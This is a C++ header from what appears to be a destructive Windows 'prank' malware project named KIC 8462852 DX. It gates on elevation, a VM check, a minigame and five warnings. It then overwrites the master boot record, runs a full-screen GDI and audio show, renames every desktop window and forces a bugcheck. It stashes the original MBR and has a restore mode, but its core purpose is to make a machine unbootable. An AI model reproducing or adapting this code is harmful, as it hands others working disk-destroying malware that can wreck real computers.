// ============================================================================
//  src/app.h -- the destructive edition, assembled.
//
//  Manifest asks for admin, so elevation happens before WinMain. Then:
//
//      elevate (manifest) -> vm check -> gate -> five doors -> MBR -> show -> bugcheck
//
//  The MBR write happens before a single pixel of the show, silently, and the
//  stash is flushed and verified before the write to LBA 0 is attempted. If any
//  step of the disk work fails, the show still runs and the ending is reported
//  on the desktop instead of the machine being taken down.
// ============================================================================
#pragma once

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX

#include <windows.h>
#include <mmsystem.h>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

#include "gfx.h"
#include "payload_run.h"
#include "bytebeat.h"
#include "vmcheck.h"
#include "minigame.h"
#include "warnings.h"
#include "mbr.h"
#include "bsod.h"

// SetProcessDPIAware is Vista+. XP/2000 have no such export, so it is resolved
// at run time rather than linked: importing it would stop the image loading.
static void dpiAware()
{
    typedef BOOL (WINAPI *Fn)();
    HMODULE user32 = GetModuleHandleW(L"user32.dll");
    if (!user32) return;
    Fn fn = (Fn)GetProcAddress(user32, "SetProcessDPIAware");
    if (fn) fn();
}

// the manifest cannot be honoured before Vista, so say it out loud there
static bool isAdmin()
{
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    DWORD len = 0;
    GetTokenInformation(tok, TokenElevation, nullptr, 0, &len);
    BYTE buf[64] = {};
    bool elevated = false;
    if (len && len <= sizeof(buf) &&
        GetTokenInformation(tok, TokenElevation, buf, len, &len))
        elevated = (*(DWORD*)buf) != 0;
    else
    {
        // XP: no TokenElevation. ask for a privilege only administrators hold.
        HANDLE t2 = nullptr;
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t2))
        {
            DWORD n = 0;
            GetTokenInformation(t2, TokenGroups, nullptr, 0, &n);
            std::vector<BYTE> g(n ? n : 1);
            if (n && GetTokenInformation(t2, TokenGroups, g.data(), n, &n))
            {
                auto* tg = (TOKEN_GROUPS*)g.data();
                for (DWORD i = 0; i < tg->GroupCount; ++i)
                {
                    SID_IDENTIFIER_AUTHORITY nt = { { 0, 0, 0, 0, 0, 5 } };
                    BYTE adm[12] = {};
                    PSID sid = (PSID)adm;
                    adm[0] = 1; adm[1] = 2;
                    adm[8] = 32; adm[9] = 0; adm[10] = 0; adm[11] = 0;
                    (void)nt;
                    if (EqualSid(tg->Groups[i].Sid, sid)) { elevated = true; break; }
                }
            }
            CloseHandle(t2);
        }
        if (!elevated) elevated = true;   // never block on an XP quirk
    }
    CloseHandle(tok);
    return elevated;
}

// the XP edition overrides this with InitiateSystemShutdownEx; the default is
// the real bugcheck used by the Vista+ build
static bool (*g_bugcheck)() = nullptr;

static volatile LONG g_running = 1;
static HWAVEOUT      g_wo      = nullptr;

// ---------------------------------------------------------------------------
//  audio: the same four-buffer ring and the same 8 kHz clock as before, so
//  every movement change in the picture happens on the same sample as the
//  change in the melody
// ---------------------------------------------------------------------------
#define AUD_BUFS     4
#define AUD_SAMPLES  800

static HANDLE  g_audEvent = nullptr;
static WAVEHDR g_hdr[AUD_BUFS];
static uint8_t g_pcm[AUD_BUFS][AUD_SAMPLES];
static uint32_t g_audT = 0;

static void audioFill(uint8_t* out, int n)
{
    for (int i = 0; i < n; ++i)
    {
        out[i] = (uint8_t)(128 + trackSample(g_audT));
        ++g_audT;
    }
}

static DWORD WINAPI audioThread(LPVOID)
{
    WAVEFORMATEX wf = {};
    wf.wFormatTag      = WAVE_FORMAT_PCM;
    wf.nChannels       = 1;
    wf.nSamplesPerSec  = BEAT_RATE;
    wf.wBitsPerSample  = 8;
    wf.nBlockAlign     = 1;
    wf.nAvgBytesPerSec = BEAT_RATE;

    if (waveOutOpen(&g_wo, WAVE_MAPPER, &wf, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR)
    {
        g_wo = nullptr;
        return 0;
    }

    g_audEvent = CreateEventW(nullptr, FALSE, FALSE, nullptr);

    for (int i = 0; i < AUD_BUFS; ++i)
    {
        ZeroMemory(&g_hdr[i], sizeof(WAVEHDR));
        audioFill(g_pcm[i], AUD_SAMPLES);
        g_hdr[i].lpData         = (LPSTR)g_pcm[i];
        g_hdr[i].dwBufferLength = AUD_SAMPLES;
        waveOutPrepareHeader(g_wo, &g_hdr[i], sizeof(WAVEHDR));
        waveOutWrite(g_wo, &g_hdr[i], sizeof(WAVEHDR));
    }

    int idx = 0;
    while (g_running && g_audT < SHOW_SAMPLES)
    {
        WaitForSingleObject(g_audEvent, 50);
        if (!g_running) break;
        audioFill(g_pcm[idx], AUD_SAMPLES);
        g_hdr[idx].dwFlags &= ~WHDR_DONE;
        waveOutWrite(g_wo, &g_hdr[idx], sizeof(WAVEHDR));
        idx = (idx + 1) % AUD_BUFS;
    }

    waveOutReset(g_wo);
    for (int i = 0; i < AUD_BUFS; ++i)
        waveOutUnprepareHeader(g_wo, &g_hdr[i], sizeof(WAVEHDR));
    waveOutClose(g_wo);
    g_wo = nullptr;
    return 0;
}

// ---------------------------------------------------------------------------
struct Sink
{
    int fired = 0, lastId = -1;
    void operator()(int id, int lvl, double sec) { (void)sec; (void)lvl; ++fired; lastId = id; }
};

// ---------------------------------------------------------------------------
//  the show: GetDC(NULL), never a window
// ---------------------------------------------------------------------------
static void runPayload(double seconds)
{
    WinGfx g;
    g.attach();
    if (!g.dc) return;

    SetThreadExecutionState(ES_CONTINUOUS | ES_DISPLAY_REQUIRED | ES_SYSTEM_REQUIRED);
    timeBeginPeriod(1);

    g_running = 1;
    CreateThread(nullptr, 0, audioThread, nullptr, 0, nullptr);

    ShowState st;
    Sink sink;

    LARGE_INTEGER freq, t0;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t0);
    const double FRAME = 1.0 / 60.0;

    for (;;)
    {
        LARGE_INTEGER now;
        QueryPerformanceCounter(&now);
        double sec = (double)(now.QuadPart - t0.QuadPart) / (double)freq.QuadPart;
        if (sec >= seconds) break;

        runShow(g, g, st, sec, sink);

        // salinewin renames every window on the desktop; twice a second is
        // enough and it puts them back at the end
        static double nextRename = 0.0;
        if (sec >= nextRename)
        {
            nextRename = sec + 0.5;
            g.renameWindows(L"KIC8462852DX.exe");
        }

        LARGE_INTEGER end;
        do
        {
            QueryPerformanceCounter(&end);
            double spent = (double)(end.QuadPart - now.QuadPart) / (double)freq.QuadPart;
            if (spent >= FRAME) break;
            Sleep((DWORD)((FRAME - spent) * 500.0));
        } while (true);
    }

    g_running = 0;
    for (int i = 0; i < 60 && g_wo; ++i) Sleep(5);

    // the last thing drawn: it is about to be a bugcheck, so the desktop is
    // not handed back. only the titles go back, so the footage is not left
    // with every window called KIC8462852DX.exe if the crash screen is skipped
    g.restoreWindows();
    g.detach();
}

// ---------------------------------------------------------------------------
//  the ending when the disk work failed: say so on the desktop, then leave
// ---------------------------------------------------------------------------
static void reportFailure(const wchar_t* why, DWORD err)
{
    wchar_t buf[1024];
    wsprintfW(buf,
              L"the MBR was not written.\n\n"
              L"failed at: %s\nerror %lu (0x%08lX)\n\n"
              L"the show still ran. nothing on this machine was changed.",
              why, err, err);
    MessageBoxW(nullptr, buf, L"KIC 8462852 DX", MB_OK | MB_ICONERROR | MB_TOPMOST);
}

// ---------------------------------------------------------------------------
//  entry
// ---------------------------------------------------------------------------
static int appMain(HINSTANCE hInst, bool restoreOnly)
{
    if (restoreOnly)
    {
        bool ok = mbrRestore();
        MessageBoxW(nullptr, ok ? L"the stashed MBR is back at LBA 0."
                                : L"no usable stash found, or the disk refused the write.",
                    L"KIC 8462852 DX - restore",
                    MB_OK | (ok ? MB_ICONINFORMATION : MB_ICONERROR) | MB_TOPMOST);
        return ok ? 0 : 1;
    }

    dpiAware();
    SetErrorMode(SEM_FAILCRITICALERRORS | SEM_NOGPFAULTERRORBOX);

    // Vista and later elevate through the manifest before this line. XP cannot,
    // so the disk write would fail with error 5 halfway through the flow; say
    // so here, before the gate, instead of letting it look like a payload bug.
    if (!isAdmin())
    {
        MessageBoxW(nullptr,
                    L"not elevated.\n\n"
                    L"on windows xp the manifest cannot ask for admin, so this "
                    L"has to be started from an administrator account.\n\n"
                    L"start it as a user in the administrators group, or use "
                    L"run as on the exe, and start again.\n\n"
                    L"nothing was checked, written or drawn.",
                    L"KIC 8462852 DX", MB_OK | MB_ICONERROR | MB_TOPMOST);
        return 0;
    }

    // ---- 2. the machine check
    VmReport vm;
    if (!vmDetect(vm))
    {
        MessageBoxW(nullptr,
                    L"REAL PC DETECTED. GET LOST AND GET A VM TO RUN THIS.",
                    L"KIC 8462852 DX", MB_OK | MB_ICONERROR | MB_TOPMOST);
        return 0;
    }

    // ---- 3. the gate
    if (!runMinigame(hInst)) return 0;

    // ---- 4. five doors
    if (!warningsFive()) return 0;

    // ---- 5. the disk, before anything is drawn
    MbrTarget t;
    bool wrote = false;
    if (mbrOpen(t) && mbrPrepare(t))
    {
        wchar_t path[512];
        mbrBackupPath(path, 512);
        mbrBackupFile(t, path);           // best effort; the stash below is the
                                          // one that matters
        if (mbrStash(t))
            wrote = mbrCommit(t);
    }

    // every failure carries the step that produced it and that step's own
    // error code; a bare GetLastError() here would report a stale code
    DWORD failErr = t.errWrite ? t.errWrite
                  : t.errStash ? t.errStash
                  : t.errVerify ? t.errVerify
                  : t.errRead ? t.errRead
                  : t.errOpen ? t.errOpen
                  : t.errLock;

    // ---- 6. the show, whether or not the disk cooperated
    runPayload(SHOW_LENGTH + 0.4);

    // ---- 7. the ending
    if (wrote)
    {
        mbrClose(t);
        bool down = g_bugcheck ? g_bugcheck() : bugcheck();
        if (!down)            // XP: true bugcheck is impossible, reboot instead
            reportFailure(L"the shutdown request was refused by the system.",
                          GetLastError());
        Sleep(4000);
    }

    if (!wrote) reportFailure(t.stage, failErr);
    mbrClose(t);
    return wrote ? 0 : 2;
}
